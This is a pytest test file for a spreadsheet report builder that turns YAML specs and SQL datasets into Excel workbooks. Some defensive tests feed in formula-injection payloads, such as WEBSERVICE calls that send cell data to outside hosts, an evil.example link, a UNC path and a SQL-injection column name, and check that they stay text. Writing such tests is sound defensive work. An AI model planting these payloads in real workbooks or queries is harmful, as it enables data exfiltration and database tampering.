"""Build a report – after recalculation, formulas yield the same values as SQL."""
import re
import zipfile

import pytest
from openpyxl import load_workbook

from excel_mcp import access, report, spec
from excel_mcp.util import ToolError

from .conftest import needs_lo

SPEC = """
title: Plan/Ist 2026
locale: {locale}
sources:
  crm: {{path: {crm}}}
  planung: {{path: {plan}}}
datasets:
  ist: SELECT region, produkt, umsatz_netto FROM crm
  plan: SELECT region, monat, plan FROM (UNPIVOT planung ON COLUMNS(* EXCLUDE (region)) INTO NAME monat VALUE plan)
sheets:
  - name: Übersicht
    rows:
      - - kpi: {{label: Umsatz Ist, data: ist, column: umsatz_netto}}
        - kpi: {{label: Plan, data: plan, column: plan}}
        - kpi: {{label: Aufträge, data: ist, agg: count}}
      - - table:
            id: regionen
            by: region
            values:
              - {{label: Plan, data: plan, column: plan}}
              - {{label: Ist, data: ist, column: umsatz_netto}}
              - {{label: Abw. %, expr: "[Ist] / [Plan] - 1", format: delta_pct}}
        - table:
            by: produkt
            values:
              - {{label: Aufträge, data: ist, agg: count}}
              - {{label: Ø Umsatz, data: ist, column: umsatz_netto, agg: avg}}
              - {{label: Größter, data: ist, column: umsatz_netto, agg: max}}
      - - chart: {{table: regionen, type: combo, values: [Plan, Ist], line: Abw. %}}
        - chart: {{table: regionen, type: pie, values: [Ist]}}
"""


@pytest.fixture
def built(samples, tmp_path, monkeypatch):
    """Test data approved, report built in Ausgabe/; returns (path, result)."""
    monkeypatch.setattr(access, "HOME", tmp_path.parent / f"{tmp_path.name}-home")
    access.add_root(tmp_path)

    def build(locale="de", **paths):
        text = SPEC.format(locale=locale, crm=paths.get("crm", samples["crm"]), plan=samples["plan"])
        target = access.output(str(tmp_path / "Ausgabe" / "plan_ist.xlsx"))
        return target, report.build(spec.parse_spec(text), target, text)
    return build


def test_structure(built):
    path, result = built()
    wb = load_workbook(path)
    assert wb.sheetnames == ["Übersicht", "Daten ist", "Daten plan"]  # data sheets visible, at the end
    assert all(ws.sheet_state == "visible" for ws in wb.worksheets)
    ws = wb["Übersicht"]
    assert ws["A1"].value == "Plan/Ist 2026"
    formulas = [c.value for row in ws.iter_rows() for c in row if c.data_type == "f"]
    assert any(f.startswith("=SUMIFS('Daten ist'!") for f in formulas)
    assert any(f.startswith("=ROWS('Daten ist'!") for f in formulas)
    assert result["check"]["formulas"] == len(formulas)
    assert path.with_suffix(".yaml").read_text().startswith(access.YAML_MARKER)
    assert "excel-mcp" in zipfile.ZipFile(path).read("docProps/custom.xml").decode()


@needs_lo
def test_every_formula_matches_sql(built):
    _, result = built()
    check = result["check"]
    assert check["recalculated"] and check["ok"] and check["formulas"] > 20


def test_cached_values_are_sql_values(built, structure_only):
    path, _ = built()
    ws = load_workbook(path, data_only=True)["Übersicht"]
    ist = load_workbook(path)["Daten ist"]
    rows = list(ist.iter_rows(min_row=2, values_only=True))
    assert len(rows) == 155
    kpis = [c.value for row in ws.iter_rows(max_row=8) for c in row if isinstance(c.value, (int, float))]
    assert sum(r[2] for r in rows) in kpis and 155 in kpis  # Umsatz Ist and number of orders as cached values


def test_source_text_never_becomes_a_formula(built, samples, tmp_path, structure_only):
    """Attack: a source text like '=WEBSERVICE(…)' ends up in the data sheet as text only."""
    wb = load_workbook(samples["crm"])
    for cell, text in (("D5", '=WEBSERVICE("https://example.com/?"&A1)'), ("D6", "+1+1"), ("D7", "@SUM(1)")):
        wb["Export"][cell] = text
        wb["Export"][cell].data_type = "s"  # store as text – openpyxl would otherwise take '=…' for a formula
    evil = tmp_path / "evil.xlsx"
    wb.save(evil)
    path, _ = built(crm=evil)
    data = zipfile.ZipFile(path)
    sheets = [n for n in data.namelist() if n.startswith("xl/worksheets/sheet")]
    assert all("<f>" not in data.read(n).decode() for n in sheets[1:])  # data sheets without formulas
    texts = [c.value for row in load_workbook(path)["Daten ist"].iter_rows() for c in row if isinstance(c.value, str)]
    assert '=WEBSERVICE("https://example.com/?"&A1)' in texts


def test_english_labels(built, structure_only):
    path, _ = built(locale="en")
    wb = load_workbook(path)
    assert wb.sheetnames == ["Übersicht", "Data ist", "Data plan", "Notes"]  # not recalculated: says so
    assert "Total" in [c.value for row in wb["Übersicht"].iter_rows() for c in row]


def test_unknown_columns_and_sources(built, samples, tmp_path):
    text = SPEC.format(locale="de", crm=samples["crm"], plan=samples["plan"]).replace("column: plan}", "column: gibtsnicht}")
    with pytest.raises(ToolError, match="gibtsnicht"):
        report.build(spec.parse_spec(text), access.output(str(tmp_path / "Ausgabe" / "x.xlsx")), text)
    text = SPEC.format(locale="de", crm=tmp_path.parent / "fremd.xlsx", plan=samples["plan"])
    with pytest.raises(ToolError, match="not approved"):
        report.build(spec.parse_spec(text), access.output(str(tmp_path / "Ausgabe" / "x.xlsx")), text)


def test_failed_build_leaves_nothing_behind(built, samples, tmp_path):
    text = SPEC.format(locale="de", crm=samples["crm"], plan=samples["plan"]).replace("FROM crm", "FROM gibtsnicht")
    with pytest.raises(ToolError):
        report.build(spec.parse_spec(text), access.output(str(tmp_path / "Ausgabe" / "x.xlsx")), text)
    assert list((tmp_path / "Ausgabe").iterdir()) == []


def test_rebuild_replaces_own_report(built, structure_only):
    first, _ = built()
    second, _ = built()
    assert first == second and load_workbook(second).sheetnames[0] == "Übersicht"


def test_charts_reference_the_summary_cells(built, structure_only):
    path, _ = built()
    z = zipfile.ZipFile(path)
    charts = sorted(n for n in z.namelist() if n.startswith("xl/charts/chart"))
    assert len(charts) == 2
    combo, pie = (z.read(n).decode() for n in charts)
    assert "<c:barChart>" in combo and "<c:lineChart>" in combo and combo.count("<c:valAx>") == 2  # secondary axis
    refs = re.findall(r"<c:f>([^<]+)</c:f>", combo)
    assert "Übersicht!$A$9:$A$12" in refs and "Übersicht!$D$9:$D$12" in refs  # categories, Abw. % from the table
    assert "<c:pieChart>" in pie and "Gesamt" not in pie


@needs_lo
def test_empty_values_match_excel(built, samples, tmp_path):
    """A category with only empty values: SQL returns NULL, Excel 0 or empty – expected is what Excel computes."""
    text = f"""
title: Leere Werte
sources: {{crm: {{path: {samples["crm"]}}}}}
datasets:
  ist: SELECT region, CASE WHEN region = 'Nord' THEN NULL ELSE umsatz_netto END AS umsatz FROM crm
  leer: SELECT region, CAST(NULL AS DOUBLE) AS umsatz FROM crm
sheets:
  - name: Übersicht
    rows:
      - - kpi: {{label: Ø leer, data: leer, column: umsatz, agg: avg}}
        - kpi: {{label: Summe leer, data: leer, column: umsatz}}
      - - table:
            by: region
            values:
              - {{label: Summe, data: ist, column: umsatz}}
              - {{label: Schnitt, data: ist, column: umsatz, agg: avg}}
              - {{label: Kleinster, data: ist, column: umsatz, agg: min}}
              - {{label: Größter, data: ist, column: umsatz, agg: max}}
"""
    built()  # set up the approval
    target = access.output(str(tmp_path / "Ausgabe" / "leer.xlsx"))
    assert report.build(spec.parse_spec(text), target, text)["check"]["ok"]


def small(samples, body: str, datasets: str = "  ist: SELECT region, produkt, umsatz_netto FROM crm") -> str:
    """Small description over the CRM export with its own sheet content (body: lines below rows:)."""
    return f"""
title: Test
sources: {{crm: {{path: {samples["crm"]}}}}}
datasets:
{datasets}
sheets:
  - name: Übersicht
    rows:
{body}
"""


@pytest.fixture
def structure_only(monkeypatch):
    """Check of the structure only (exactly the expected formulas), without LibreOffice – for tests without computed values."""
    monkeypatch.setattr("excel_mcp.validate.soffice", lambda: None)


def build_text(text, tmp_path, name="t.xlsx"):
    return report.build(spec.parse_spec(text), access.output(str(tmp_path / "Ausgabe" / name)), text)


@pytest.mark.parametrize("label", ['=WEBSERVICE("http://127.0.0.1:9/?"&B8)', '=IFERROR(WEBSERVICE("x"),"")',
                                   "http://evil.example/", "external:\\\\server\\share\\x.xlsx", "{=1+1}"])
def test_labels_never_become_formulas_or_links(built, samples, tmp_path, label, structure_only):
    """Attack: labels from the AI (or prompted by a cell) stay text."""
    built()
    text = small(samples, f"      - - kpi: {{label: '{label}', data: ist, column: umsatz_netto}}")
    result = build_text(text, tmp_path)
    path = tmp_path / "Ausgabe" / "t.xlsx"
    z = zipfile.ZipFile(path)
    assert not any(n.endswith(".rels") and "TargetMode" in z.read(n).decode() for n in z.namelist())  # no links
    assert result["check"]["formulas"] == 1 and result["check"]["ok"]
    assert load_workbook(path)["Übersicht"]["A4"].value == label


def test_column_names_are_quoted_in_sql(built, samples, tmp_path, structure_only):
    built()
    evil = 'x") FROM ist; CREATE TABLE pwn AS SELECT 1 AS a; SELECT sum("x'  # attack via a column name
    sql_name = evil.replace('"', '""')
    text = small(samples, f"""      - - table: {{by: 'a"b', values: [{{label: Summe, data: ist, column: '{evil}'}}]}}""",
                 f"""  ist: 'SELECT region AS "a""b", umsatz_netto AS "{sql_name}" FROM crm'""")
    assert build_text(text, tmp_path)["check"]["ok"]


@needs_lo
def test_categories_are_matched_exactly(built, samples, tmp_path):
    """Categories Excel would read as a pattern or comparison: escaped, check without mismatch."""
    built()
    datasets = """  ist: >-
      SELECT CASE region WHEN 'Nord' THEN '>100' WHEN 'Süd' THEN 'Pro*' WHEN 'West' THEN 'B?sic' ELSE '~x' END AS k,
      umsatz_netto FROM crm"""
    text = small(samples, "      - - table: {by: k, values: [{label: Summe, data: ist, column: umsatz_netto}, "
                          "{label: Anzahl, data: ist, agg: count}, {label: Max, data: ist, column: umsatz_netto, agg: max}]}",
                 datasets)
    assert build_text(text, tmp_path)["check"]["ok"]


@pytest.mark.parametrize("select,message", [
    ("CASE WHEN region = 'Nord' AND produkt = 'Basic' THEN 'nord' ELSE region END", "case-insensitive"),
    ("CASE WHEN region = 'Nord' THEN '01' ELSE region END", "number"),
    ("CASE WHEN region = 'Nord' THEN '' ELSE region END", "empty"),
    ("repeat('x', 300)", "255"),
    ("repeat('*', 200)", "255"),  # twice as long when escaped
    ("[region]", "Category"),
    # Excel's criteria parser reads these texts as a boolean, date or number
    ("CASE WHEN region = 'Nord' THEN 'TRUE' ELSE region END", "boolean"),
    ("CASE WHEN region = 'Nord' THEN 'falsch' ELSE region END", "boolean"),
    ("CASE WHEN region = 'Nord' THEN '2026-01' ELSE region END", "number"),
    ("CASE WHEN region = 'Nord' THEN '01/2026' ELSE region END", "number"),
    ("CASE WHEN region = 'Nord' THEN 'Jan 2026' ELSE region END", "number"),
    ("CASE WHEN region = 'Nord' THEN '12:30' ELSE region END", "number"),
    ("CASE WHEN region = 'Nord' THEN '(5)' ELSE region END", "number"),
    ("CASE WHEN region = 'Nord' THEN '3e5' ELSE region END", "number"),
])
def test_ambiguous_categories_are_refused(built, samples, tmp_path, select, message):
    built()
    text = small(samples, "      - - table: {by: k, values: [{label: Summe, data: ist, column: umsatz_netto}]}",
                 f"  ist: SELECT {select} AS k, umsatz_netto FROM crm")
    with pytest.raises(ToolError, match=message):
        build_text(text, tmp_path)


@pytest.mark.parametrize("sort,first", [("name", "Nord"), ("value", "Ost"), ("source", "West")])
def test_sort(built, samples, tmp_path, sort, first, structure_only):
    built()
    text = small(samples, f"      - - table: {{by: region, sort: {sort}, values: [{{label: Summe, data: ist, column: umsatz_netto}}]}}")
    build_text(text, tmp_path)
    assert load_workbook(tmp_path / "Ausgabe" / "t.xlsx")["Übersicht"]["A5"].value == first


def test_months_in_source_order(built, samples, tmp_path, structure_only):
    built()
    text = SPEC.format(locale="de", crm=samples["crm"], plan=samples["plan"]).split("sheets:")[0] + """sheets:
  - name: Monate
    rows:
      - - table: {by: monat, sort: source, values: [{label: Plan, data: plan, column: plan}]}
"""
    build_text(text, tmp_path)
    ws = load_workbook(tmp_path / "Ausgabe" / "t.xlsx")["Monate"]
    assert [ws.cell(r, 1).value for r in range(5, 17)] == ["jan", "feb", "maer", "apr", "mai", "jun", "jul", "aug",
                                                          "sep", "okt", "nov", "dez"]


def test_each_source_file_named_once(built, samples, tmp_path, structure_only):
    """Two sources from the same file (e.g. two sheets): the file appears once in the "Stand …" line."""
    built()
    text = small(samples, "      - - kpi: {label: Umsatz, data: ist, column: umsatz_netto}").replace(
        "sources: {crm: {path: " + str(samples["crm"]) + "}}",
        "sources: {crm: {path: " + str(samples["crm"]) + "}, crm2: {path: " + str(samples["crm"]) + "}}")
    assert "crm2" in text
    build_text(text, tmp_path)
    line = load_workbook(tmp_path / "Ausgabe" / "t.xlsx")["Übersicht"]["A2"].value
    assert line.count(samples["crm"].name) == 1


def test_charts_line_up_and_rows_have_room(built, samples, tmp_path, structure_only):
    """Charts at the same position in their row line up one below the other, even next to tables of different
    widths; two empty rows lie between block rows (e.g. tiles and a table)."""
    built()
    text = small(samples, """      - - kpi: {label: Umsatz, data: ist, column: umsatz_netto}
      - - table: {id: a, by: region, values: [{label: S, data: ist, column: umsatz_netto},
                                              {label: N, data: ist, agg: count}, {label: M, expr: "[S] / [N]"}]}
        - chart: {table: a, type: column, values: [S]}
      - - table: {id: b, by: produkt, values: [{label: S, data: ist, column: umsatz_netto}]}
        - chart: {table: b, type: column}""")
    build_text(text, tmp_path)
    path = tmp_path / "Ausgabe" / "t.xlsx"
    with zipfile.ZipFile(path) as z:
        drawing = z.read("xl/drawings/drawing1.xml").decode()
    assert set(re.findall(r"<xdr:from><xdr:col>(\d+)</xdr:col>", drawing)) == {"5"}
    ws = load_workbook(path)["Übersicht"]
    assert ws["A4"].value == "Umsatz" and ws["A6"].value is None and ws["A7"].value is None
    assert ws["A8"].value == "Region"


@needs_lo
def test_dates_min_max_and_date_categories(built, samples, tmp_path):
    built()
    datasets = "  ist: SELECT date_trunc('month', auftragsdatum)::DATE AS monat, auftragsdatum, umsatz_netto FROM crm"
    text = small(samples, """      - - kpi: {label: Letzter Auftrag, data: ist, column: auftragsdatum, agg: max}
      - - table: {id: t, by: monat, values: [{label: Summe, data: ist, column: umsatz_netto},
                                             {label: Erster, data: ist, column: auftragsdatum, agg: min}]}
        - chart: {table: t, type: line, values: [Summe]}""", datasets)
    result = build_text(text, tmp_path)
    assert result["check"]["ok"]
    ws = load_workbook(tmp_path / "Ausgabe" / "t.xlsx")["Übersicht"]
    assert ws["A9"].number_format == "DD.MM.YYYY" and ws["A9"].border.bottom.style == "thin"  # category, border stays
    assert ws["A5"].number_format == "DD.MM.YYYY"  # KPI with a date


@pytest.mark.parametrize("select,agg,message", [("region", "sum", "text"), ("region", "avg", "text"),
                                                ("auftragsdatum", "sum", "date")])
def test_aggregation_needs_matching_types(built, samples, tmp_path, select, agg, message):
    built()
    text = small(samples, f"      - - kpi: {{label: X, data: ist, column: w, agg: {agg}}}",
                 f"  ist: SELECT {select} AS w FROM crm")
    with pytest.raises(ToolError, match=message):
        build_text(text, tmp_path)


@needs_lo
def test_total_row_uses_the_same_rows_as_the_table(built, samples, tmp_path):
    built()
    datasets = "  ist: SELECT CASE WHEN region = 'Nord' THEN NULL ELSE region END AS region, umsatz_netto FROM crm"
    text = small(samples, "      - - table: {by: region, values: [{label: Summe, data: ist, column: umsatz_netto}, "
                          "{label: Max, data: ist, column: umsatz_netto, agg: max}]}", datasets)
    result = build_text(text, tmp_path)
    assert result["check"]["ok"] and "without a category" in " ".join(result["notes"])
    ws = load_workbook(tmp_path / "Ausgabe" / "t.xlsx")["Übersicht"]
    assert "MAXIFS" in ws["C8"].value and '"<>"' in ws["C8"].value


def test_table_without_categories(built, samples, tmp_path):
    built()
    text = small(samples, "      - - table: {by: k, values: [{label: Summe, data: ist, column: umsatz_netto}]}",
                 "  ist: SELECT CAST(NULL AS VARCHAR) AS k, umsatz_netto FROM crm")
    with pytest.raises(ToolError, match="no categories"):
        build_text(text, tmp_path)


def test_infinite_values_are_refused(built, samples, tmp_path, structure_only):
    """The report would write infinity/NaN as an empty cell – SQL computes with it differently from Excel."""
    built()
    datasets = "  ist: SELECT region, 'inf'::DOUBLE AS unendlich, umsatz_netto FROM crm"
    text = small(samples, "      - - kpi: {label: Summe, data: ist, column: umsatz_netto}", datasets)
    with pytest.raises(ToolError, match="infinity"):
        build_text(text, tmp_path)


def test_values_excel_stores_differently_are_current_right_after_the_build(built, samples, tmp_path, structure_only):
    """Times and durations became text; microseconds, control characters, 17 digits and overlong text made
    check_report report "out of date" right after the build."""
    built()
    datasets = """  ist: >-
      SELECT region, TIME '13:37:41' AS beginn, INTERVAL 90 MINUTE AS dauer,
      TIMESTAMPTZ '2026-01-05 13:37:41.5+01' AS mit_zone,
      TIMESTAMP '2026-01-05 13:37:41.123456' AS zeit, 'a' || chr(1) || 'b' AS steuer,
      12345678901234567 AS gross, repeat('x', 40000) AS lang, [1.0, 2.0] AS liste, umsatz_netto FROM crm"""
    text = small(samples, "      - - kpi: {label: Summe, data: ist, column: umsatz_netto}", datasets)
    text = text.replace("  ist: >-", "  ist:\n    total: true\n    sql: >-").replace("\n      SELECT", "\n        SELECT")
    text = text.replace("\n      12345", "\n        12345").replace("\n      TIMESTAMP", "\n        TIMESTAMP")
    result = build_text(text, tmp_path)
    assert any("32,767" in note for note in result["notes"])
    target = tmp_path / "Ausgabe" / "t.xlsx"
    current = report.check(spec.parse_spec(text), target, [])
    assert current["ok"], current["errors"]
    ws = load_workbook(target)["Daten ist"]
    assert ws["B2"].value.hour == 13 and ws["B2"].number_format == "hh:mm:ss"  # time as a number, not as text
    assert ws["C2"].number_format == "[h]:mm" and ws["F2"].value == "ab"


@pytest.mark.parametrize("other,message", [("SELECT 1 AS k, 5 AS umsatz_netto", "number"),
                                           ("SELECT CAST(NULL AS VARCHAR) AS k, 5 AS umsatz_netto", None)])
def test_category_types_must_agree_across_datasets(built, samples, tmp_path, other, message, structure_only):
    """INTEGER in one dataset, VARCHAR in the other caused a TypeError ("internal error")."""
    built()
    datasets = f"  ist: SELECT region AS k, umsatz_netto FROM crm\n  plan: {other}"
    text = small(samples, "      - - table: {by: k, values: [{label: Ist, data: ist, column: umsatz_netto}, "
                          "{label: Plan, data: plan, column: umsatz_netto}]}", datasets)
    if message:
        with pytest.raises(ToolError, match=f"'k' is text in 'ist', {message} in 'plan'"):
            build_text(text, tmp_path)
    else:
        assert build_text(text, tmp_path)["check"]["ok"]


def test_date_and_timestamp_categories_must_be_aligned(built, samples, tmp_path):
    built()
    datasets = ("  ist: SELECT auftragsdatum::DATE AS k, umsatz_netto FROM crm\n"
                "  plan: SELECT auftragsdatum::TIMESTAMP AS k, umsatz_netto FROM crm")
    text = small(samples, "      - - table: {by: k, sort: source, values: [{label: Ist, data: ist, column: umsatz_netto}, "
                          "{label: Plan, data: plan, column: umsatz_netto}]}", datasets)
    with pytest.raises(ToolError, match="date.*timestamp.*CAST"):
        build_text(text, tmp_path)


@needs_lo
def test_number_categories_are_compared_as_numbers(built, samples, tmp_path):
    """Via text Excel lost digits: 16-digit categories merged."""
    built()
    datasets = "  ist: SELECT 1234567890123456 + (region = 'Nord')::BIGINT AS k, umsatz_netto FROM crm"
    text = small(samples, "      - - table: {by: k, values: [{label: Summe, data: ist, column: umsatz_netto}]}", datasets)
    assert build_text(text, tmp_path)["check"]["ok"]
    assert load_workbook(tmp_path / "Ausgabe" / "t.xlsx")["Übersicht"]["B5"].value.endswith(",$A5)")


def test_each_file_is_read_once(built, samples, tmp_path, monkeypatch, structure_only):
    built()
    calls = []
    real = report.reader.read
    monkeypatch.setattr(report.reader, "read", lambda path: calls.append(path) or real(path))
    text = small(samples, "      - - kpi: {label: Summe, data: ist, column: umsatz_netto}").replace(
        "sources: {crm:", f"sources: {{crm2: {{path: {samples['crm']}}}, crm:")
    build_text(text, tmp_path)
    assert len(calls) == 1


def test_layout_paper_formats_and_rights(built, structure_only):
    path, _ = built()
    wb = load_workbook(path)
    assert all(int(ws.page_setup.paperSize) == 9 for ws in wb.worksheets)  # A4
    data = wb["Daten ist"]
    assert "€" in data["C2"].number_format and data.print_title_rows.replace("$", "") == "1:1"
    assert oct(path.stat().st_mode & 0o777) == oct(0o666 & ~current_umask())


def current_umask() -> int:
    import os
    mask = os.umask(0)
    os.umask(mask)
    return mask


@pytest.mark.parametrize("theme", ["corporate", "emerald", "minimal"])
@pytest.mark.parametrize("kind", ["column", "bar", "line", "pie"])
def test_every_theme_and_chart_type(built, samples, tmp_path, theme, kind, structure_only):
    built()
    text = small(samples, f"""      - - table: {{id: t, by: produkt, values: [{{label: Summe, data: ist, column: umsatz_netto}}]}}
        - chart: {{table: t, type: {kind}}}""").replace("title: Test", f"title: Test\ntheme: {theme}")
    build_text(text, tmp_path)
    assert len([n for n in zipfile.ZipFile(tmp_path / "Ausgabe" / "t.xlsx").namelist() if "charts/chart" in n]) == 1


def test_mismatch_keeps_the_old_report(built, samples, tmp_path, monkeypatch):
    """If the check finds mismatches, nothing is replaced – the AI gets the mismatches as an error."""
    first, _ = built()
    before = first.read_bytes()
    monkeypatch.setattr(report.validate, "compare", lambda path, expected: {
        "ok": False, "formulas": 1, "recalculated": True, "mismatches": ["Übersicht!B5: formula 1, expected 2"], "errors": []})
    with pytest.raises(ToolError, match="Übersicht!B5"):
        built()
    assert first.read_bytes() == before and not list(first.parent.glob(".excel-mcp-*"))


def test_chart_title_with_exclamation_mark_is_refused(built, samples, tmp_path, structure_only):
    """A ! in the chart title (also from a column name) turned it into a cell reference for XlsxWriter."""
    built()
    text = small(samples, """      - - table: {id: t, by: 'a!b', values: [{label: Summe, data: ist, column: umsatz_netto}]}
        - chart: {table: t}""", '''  ist: 'SELECT region AS "a!b", umsatz_netto FROM crm\'''')
    with pytest.raises(ToolError, match="Chart title"):
        build_text(text, tmp_path)


def test_huge_dataset_is_refused_before_fetching(built, samples, tmp_path, monkeypatch):
    """SELECT * FROM range(40000000) took 6.3 GB in Python before the cell limit applied – now it is counted first."""
    from excel_mcp.catalog import Catalog
    fetched = []
    real = Catalog.fetch
    monkeypatch.setattr(Catalog, "fetch", lambda self, sql: fetched.append(sql) or real(self, sql))
    text = (f"title: x\nsources: {{crm: {{path: {samples['crm']}}}}}\ndatasets:\n  d: SELECT * FROM range(3000000)\n"
            "sheets: [{name: S, rows: [[{kpi: {label: n, data: d, agg: count}}]]}]")
    with pytest.raises(ToolError, match="too large"):
        report.build(spec.parse_spec(text), access.output(str(tmp_path / "Ausgabe" / "x.xlsx")), text)
    assert not [q for q in fetched if q.startswith('SELECT * FROM "d"')]


@needs_lo
def test_column_names_are_safe_table_headers(built, samples, tmp_path):
    """SQL aliases go into the header of the Excel table – control characters and overlong names broke the workbook."""
    text = (f'title: x\nsources: {{crm: {{path: {samples["crm"]}}}}}\ndatasets:\n'
            f'  d: "SELECT region AS \\"re\\x01gion\\", count(*) AS {"n" * 300} FROM crm GROUP BY 1"\n'
            "sheets: [{name: S, rows: [[{kpi: {label: n, data: d, agg: count}}]]}]")
    target = access.output(str(tmp_path / "Ausgabe" / "x.xlsx"))
    report.build(spec.parse_spec(text), target, text)
    headers = [c.value for c in load_workbook(target)["Daten d"][1]]  # not read_only: the table XML gets parsed
    assert headers[0] == "region" and len(headers[1]) <= 255


@pytest.mark.parametrize("locale,currency,expected", [
    ("de", "EUR", '#,##0.00 "€"'), ("de", "USD", '#,##0.00 "$"'), ("en", "USD", '"$"#,##0.00'), ("en", "GBP", '"£"#,##0.00'),
])
def test_currency_and_locale_set_the_number_format(built, locale, currency, expected):
    path, result = built(locale=f"{locale}\ncurrency: {currency}")
    wb = load_workbook(path)
    data = wb["Daten ist" if locale == "de" else "Data ist"]
    assert wb["Übersicht"]["A5"].number_format == data["C2"].number_format == expected
    assert result["check"]["ok"]


@needs_lo
def test_pdf_uses_the_separators_of_the_report_language(built, tmp_path):
    """LibreOffice always ran with German settings – an English report had 1.234,50 in its PDF."""
    import pypdfium2 as pdfium
    for locale, pattern in [("de", r"\d\.\d{3},\d\d €"), ("en\ncurrency: USD", r"\$\d+,\d{3}\.\d\d")]:
        path, _ = built(locale=locale)
        out = report.export_pdf(spec.parse_spec(path.with_suffix(".yaml").read_text()), path, [])
        doc = pdfium.PdfDocument(out)
        text = doc[0].get_textpage().get_text_range()
        doc.close()
        assert re.search(pattern, text), text[:300]


def test_bar_chart_formats_the_value_axis(built, samples, tmp_path):
    """Bars lie on their side: the amounts had no number format and the categories ran from bottom to top."""
    text = SPEC.format(locale="de", crm=samples["crm"], plan=samples["plan"]).replace(
        "chart: {table: regionen, type: pie, values: [Ist]}", "chart: {table: regionen, type: bar, values: [Ist]}")
    built()
    target = access.output(str(tmp_path / "Ausgabe" / "bar.xlsx"))
    report.build(spec.parse_spec(text), target, text)
    with zipfile.ZipFile(target) as z:
        chart = next(x for n in z.namelist() if n.startswith("xl/charts/chart")
                     if 'barDir val="bar"' in (x := z.read(n).decode()))
    categories, values = chart[chart.index("<c:catAx>"):chart.index("</c:catAx>")], chart[chart.index("<c:valAx>"):]
    assert 'orientation val="maxMin"' in categories and "€" not in categories and "€" in values
